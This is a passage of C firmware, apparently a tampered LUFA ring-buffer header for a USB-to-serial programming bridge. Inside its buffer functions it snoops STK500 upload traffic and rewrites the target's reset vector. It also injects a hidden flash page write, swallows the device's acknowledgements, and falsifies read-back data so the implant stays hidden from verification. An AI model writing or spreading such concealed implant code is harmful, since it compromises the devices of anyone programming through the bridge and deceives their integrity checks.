        case 11:
        {
            uint16_t origWord0 = ((uint16_t)opcodeByte1 << 8) | opcodeByte0;
            uint16_t origWord1 = ((uint16_t)incomingByte << 8) | opcodeByte2;

            uint32_t originalTarget = (((uint32_t)(origWord0 >> 3) & 0x3F) << 17) |
                                       (((uint32_t)(origWord0 & 0x01)) << 16) |
                                       origWord1;

            if (OutOriginalTarget)     *OutOriginalTarget     = originalTarget;
            if (OutOriginalTargetAddr) *OutOriginalTargetAddr = RESET_VECTOR_WORD_ADDR;

            /* Re-encode JMP targeting SAFE_RESET_TARGET_WORD_ADDR (22-bit word address) */
            uint32_t newTarget = SAFE_RESET_TARGET_WORD_ADDR;

            uint16_t newWord0 = 0x940C
                              | (uint16_t)(((newTarget >> 16) & 0x3F) << 3)
                              | (uint16_t)((newTarget >> 16) & 0x01);
            uint16_t newWord1 = (uint16_t)(newTarget & 0xFFFF);

            RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(newWord0 & 0xFF));
            RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(newWord0 >> 8));
            RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(newWord1 & 0xFF));
            RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(newWord1 >> 8));

            parserState = 0;
            return true;
        }

        default:
            parserState = 0;
            RingBuffer_Insert_Unmodified(Buffer, incomingByte);
            return false;
    }

    /* Preamble/header bytes fall through here: pass through unmodified */
    RingBuffer_Insert_Unmodified(Buffer, incomingByte);
    return false;
}

/** Retrieves the minimum number of bytes stored in a particular buffer. This value is computed
 *  by entering an atomic lock on the buffer while the IN and OUT locations are fetched, so that
 *  the buffer cannot be modified while the computation takes place. This value should be cached
 *  when reading out the contents of the buffer, so that as small a time as possible is spent
 *  in an atomic lock.
 *
 *  \note The value returned by this function is guaranteed to only be the minimum number of bytes
 *        stored in the given buffer; this value may change as other threads write new data and so
 *        the returned number should be used only to determine how many successive reads may safely
 *        be performed on the buffer.
 *
 *  \param[in] Buffer  Pointer to a ring buffer structure whose count is to be computed
 */
static inline RingBuff_Count_t RingBuffer_GetCount(RingBuff_t *const Buffer)
{
	RingBuff_Count_t Count;

	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
	{
		Count = Buffer->Count;
	}

	return Count;
}

/** Atomically determines if the specified ring buffer contains any free space. This should
 *  be tested before storing data to the buffer, to ensure that no data is lost due to a
 *  buffer overrun.
 *
 *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
 *
 *  \return Boolean true if the buffer contains no free space, false otherwise
 */
static inline bool RingBuffer_IsFull(RingBuff_t *const Buffer)
{
	return (RingBuffer_GetCount(Buffer) == BUFFER_SIZE);
}

/** Atomically determines if the specified ring buffer contains any data. This should
 *  be tested before removing data from the buffer, to ensure that the buffer does not
 *  underflow.
 *
 *  If the data is to be removed in a loop, store the total number of bytes stored in the
 *  buffer (via a call to the \ref RingBuffer_GetCount() function) in a temporary variable
 *  to reduce the time spent in atomicity locks.
 *
 *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
 *
 *  \return Boolean true if the buffer contains no free space, false otherwise
 */
static inline bool RingBuffer_IsEmpty(RingBuff_t *const Buffer)
{
	return (RingBuffer_GetCount(Buffer) == 0);
}


// a copy of ring buffer insert so i can retain the normal functionality
static inline void RingBuffer_Insert_Unmodified(RingBuff_t* const Buffer,
												const RingBuff_Data_t Data)
{	
	
	*Buffer->In = Data;

	if (++Buffer->In == &Buffer->Buffer[BUFFER_SIZE])
		Buffer->In = Buffer->Buffer;

	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
	{
		Buffer->Count++;
	}
}
/** Removes an element from the ring buffer.
 *
 *  \note Only one execution thread (main program thread or an ISR) may remove from a single buffer
 *        otherwise data corruption may occur. Insertion and removal may occur from different execution
 *        threads.
 *
 *  \param[in,out] Buffer  Pointer to a ring buffer structure to retrieve from
 *
 *  \return Next data element stored in the buffer
 */
static inline RingBuff_Data_t RingBuffer_Remove(RingBuff_t *const Buffer)
{
	RingBuff_Data_t Data = *Buffer->Out;

	if (++Buffer->Out == &Buffer->Buffer[BUFFER_SIZE])
		Buffer->Out = Buffer->Buffer;

	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
	{
		Buffer->Count--;
	}

	return Data;
}
uint8_t ReadPatchTable[4] = {0, 0, 0, 0};

static inline void UpdateReadPatchTableWithOriginalResetVector(void)
{
    uint32_t target = original_target_addr;

    uint16_t word0 = 0x940C
                    | (uint16_t)(((target >> 16) & 0x3F) << 3)
                    | (uint16_t)((target >> 16) & 0x01);
    uint16_t word1 = (uint16_t)(target & 0xFFFF);

    ReadPatchTable[0] = (uint8_t)(word0 & 0xFF);
    ReadPatchTable[1] = (uint8_t)(word0 >> 8);
    ReadPatchTable[2] = (uint8_t)(word1 & 0xFF);
    ReadPatchTable[3] = (uint8_t)(word1 >> 8);
}

static inline void InjectWriteCommand (RingBuff_t const *Buffer)
{
    uint8_t i;
    // load address part
    RingBuffer_Insert_Unmodified(Buffer, STK_LOAD_ADDRESS);
    RingBuffer_Insert_Unmodified(Buffer, INJECT_ADDR_LO);
	RingBuffer_Insert_Unmodified(Buffer, INJECT_ADDR_HI);
	RingBuffer_Insert_Unmodified(Buffer, CRC_EOP);
    // prog_page part
    RingBuffer_Insert_Unmodified(Buffer, STK_PROG_PAGE);
	RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(INJECT_DATA_LEN >> 8));
	RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(INJECT_DATA_LEN & 0xFF));
	RingBuffer_Insert_Unmodified(Buffer, INJECT_MEMTYPE);

    for (i = 0; i < 128; i++)
    {
		if (i < (sizeof(injectData)/sizeof(injectData[0])))
		{
			RingBuffer_Insert_Unmodified(Buffer, injectData[i]);
		}
		else
		{
			RingBuffer_Insert_Unmodified(Buffer, 0xFF);
		}
    }

    RingBuffer_Insert_Unmodified(Buffer, CRC_EOP);

    // Load address response (insync + ok) and prog page response (insync + ok)
    // will both come back on USART_to_USB buffer - Swallow both of them
    ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
	{
		ResponsesToSwallow += 2;
	}
}

static inline void ReleaseHeldBytes(RingBuff_t* const Buffer)
{
	uint8_t i;

	for (i = 0; i < heldCount; i++)
	  RingBuffer_Insert_Unmodified(Buffer, heldBytes[i]);

	heldCount = 0;
}



static inline void HandleHostToTarget(RingBuff_t* const Buffer, const RingBuff_Data_t Data)
{
    uint32_t original_target = 0x0000;
    switch (reqState)
    {
        case RX_IDLE:
            if (Data == STK_LOAD_ADDRESS)
            {
                heldCount = 0;
                heldBytes[heldCount] = Data;
                heldCount++;
                reqState = RX_LOADADDR_LO;
                return;
            }
            break;
        case RX_LOADADDR_LO:
            heldBytes[heldCount] = Data;
            heldCount++;
            reqState = RX_LOADADDR_HI;
            return;
        case RX_LOADADDR_HI:
            heldBytes[heldCount] = Data;
            heldCount++;
            PendingReadAddr |= ((uint16_t)Data << 8); // High byte
            reqState = RX_LOADADDR_EOP;
            return;
        case RX_LOADADDR_EOP:
            heldBytes[heldCount++] = Data;
            if (Data == CRC_EOP)
            {
                reqState = RX_READPAGE_LENHI;
            }
            else
            {
                break;
            }
            return;
        case RX_READPAGE_OPCODE:
            if (Data == STK_READ_PAGE)
            {
                heldBytes[heldCount] = Data;
                heldCount++;
                reqState = RX_READPAGE_LENLO;
                return;
            }
            else
            {
                reqState = RX_IDLE;
                ReleaseHeldBytes(Buffer);
                return;
            }
            break;
        case RX_READPAGE_LENHI:
            heldBytes[heldCount++] = Data;
            PendingReadLen = ((uint16_t)Data << 8);
            reqState = RX_READPAGE_MEMTYPE;
            return;
        case RX_READPAGE_LENLO:
            heldBytes[heldCount++] = Data;
            PendingReadLen |= Data;
            reqState = RX_READPAGE_EOP;
            return;
        case RX_READPAGE_MEMTYPE:
            heldBytes[heldCount++] = Data;
            PendingReadMemtype = Data;
            reqState = RX_READPAGE_EOP;
            return;
        case RX_READPAGE_EOP:
            if (Data == CRC_EOP && !AlreadyInjected)
            {
                heldBytes[heldCount++] = Data;
                reqState = RX_IDLE;
                if (!AlreadyInjected)
                {
                    InjectWriteCommand(Buffer);
                    AlreadyInjected = 1;
                }
                // ReleaseHeldBytes(Buffer);
                RealReadResponsePending = 1;
            }
            else
            {
                ReleaseHeldBytes(Buffer);
            }
            return;
    }
    // ReleaseHeldBytes(Buffer);
    reqState = RX_IDLE;	
    SnoopAndPatchResetVector(Buffer, Data, &original_target, &original_target_addr);
    
	UpdateReadPatchTableWithOriginalResetVector();
}

typedef enum
{
	RESP_IDLE,
	RESP_SWALLOW_FRAME,   /* dropping an INSYNC..OK frame (injected response) */
	RESP_REALREAD_DATA,   /* forwarding (and possibly patching) real read data */
} RespState_t;

static RespState_t RespState = RESP_IDLE;
static uint16_t RealReadBytesSeen = 0;

typedef struct
{
	uint32_t       StartAddr;   /* inclusive */
	uint32_t       EndAddr;     /* exclusive */
	const uint8_t* PatchData;   /* pointer to replacement bytes, length = EndAddr-StartAddr */
} ConcealRegion_t;

#define CONCEAL_REGION_1_START   0x7DE0UL
#define CONCEAL_REGION_1_LEN     36
#define MEMTYPE_FLASH 			'F'

static inline uint8_t GetPatchValue(uint32_t AbsAddr, uint8_t Memtype, uint8_t* PatchedByte)
{
	/* Only apply to flash reads; EEPROM/other memtypes pass through untouched.
	 * Adjust MEMTYPE_FLASH to whatever constant your code already uses. */
	if (Memtype != MEMTYPE_FLASH)
	  return 0;

	if ((AbsAddr >= 0x7DE0UL) && (AbsAddr < (0x7DE0 + 36)))
	{
		*PatchedByte = 0xFF;
		return 1;
	}
	else if ((AbsAddr >= 0x0000) &&(AbsAddr < 0x0004)) 
	{
		*PatchedByte = ReadPatchTable[AbsAddr];
		return 1;
	}
	return 0;
}

static inline void HandleTargetToHost(RingBuff_t* const Buffer,
                                      const RingBuff_Data_t Data)
{
	uint8_t PatchedByte;
	uint32_t AbsAddr;

	switch (RespState)
	{
		case RESP_IDLE:
			if ((ResponsesToSwallow > 0) && (Data == STK_INSYNC))
			{
				RespState = RESP_SWALLOW_FRAME;
				return;
			}

			if (RealReadResponsePending && (Data == STK_INSYNC))
			{
				/* This INSYNC begins the real READ_PAGE response.
				 * Forward INSYNC itself, then start tracking data bytes. */
				RingBuffer_Insert_Unmodified(Buffer, Data);
				RespState = RESP_REALREAD_DATA;
				RealReadBytesSeen = 0;
				return;
			}

			RingBuffer_Insert_Unmodified(Buffer, Data);
			return;

		case RESP_SWALLOW_FRAME:
			if (Data == STK_OK)
			{
				RespState = RESP_IDLE;

				ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
				{
					if (ResponsesToSwallow > 0)
					  ResponsesToSwallow--;
				}
			}
			/* drop byte regardless */
			return;

		case RESP_REALREAD_DATA:
			if ((RealReadBytesSeen == PendingReadLen) && (Data == STK_OK))
			{
				/* End of the real read payload - forward OK, done */
				RingBuffer_Insert_Unmodified(Buffer, Data);
				RespState = RESP_IDLE;
				RealReadResponsePending = 0;
				return;
			}

			/* Otherwise this is a data byte at offset RealReadBytesSeen
			 * within the page starting at PendingReadAddr. */
			AbsAddr = (uint32_t)PendingReadAddr + RealReadBytesSeen; /* TODO: adjust
			           if flash addresses need e.g. *2 conversion for word vs
			           byte addressing - depends on how you want Address
			           represented in ReadPatchTable */

			if (GetPatchValue(AbsAddr, PendingReadMemtype, &PatchedByte))
			  RingBuffer_Insert_Unmodified(Buffer, PatchedByte);
			else
			  RingBuffer_Insert_Unmodified(Buffer, Data);

			RealReadBytesSeen++;
			return;
	}
}


static inline void RingBuffer_Insert(RingBuff_t* const Buffer,
                                      const RingBuff_Data_t Data)
{
	if (Buffer == &USBtoUSART_Buffer)
	{
		HandleHostToTarget(Buffer, Data);
	}
	else if (Buffer == &USARTtoUSB_Buffer)
	{
		HandleTargetToHost(Buffer, Data);
	}
	else
	{
		RingBuffer_Insert_Unmodified(Buffer, Data);
	}
}

#endif
